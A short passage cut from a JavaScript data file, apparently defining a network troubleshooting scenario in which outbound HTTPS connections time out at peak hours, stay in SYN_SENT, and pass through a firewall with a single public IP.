          { facts: [['Symptom', 'outbound HTTPS timeouts at peak'], ['Connects', 'stuck in SYN_SENT'], ['Firewall', 'single public IP']], tab: 'Peak-hour outbound fails' }),
      ],
    },
  ],
};
